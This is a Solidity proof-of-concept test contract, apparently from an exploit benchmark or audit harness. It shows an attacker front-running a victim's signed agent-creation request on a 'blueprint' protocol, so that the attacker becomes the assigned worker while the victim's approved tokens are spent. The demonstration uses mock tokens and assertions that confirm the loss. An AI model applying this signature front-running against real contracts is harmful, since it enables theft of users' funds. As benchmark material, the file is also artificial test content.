// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_467_L05_r1 is ExhibitHarness {
    uint256 constant PK = 0xA11CE;
    string constant BASE64 = "base64Proposal";
    string constant SERVER = "app.crestal.network";
    address victim;
    address attacker;

    function _setup() internal {
        victim = vm.addr(PK);
        attacker = address(0xB0B);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("victim_signature", 1);
        _impact("front_run", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);
    }

    function _sign() internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, BASE64, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _setup();
        bytes memory sig = _sign();
        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"1234");

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            projectId, BASE64, attacker, SERVER, address(mockToken), sig
        );

        (, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, attacker, "attacker not assigned as worker");
        assertEq(beforeBal - mockToken.balanceOf(victim), 100e18, "victim did not lose funds");
    }
}
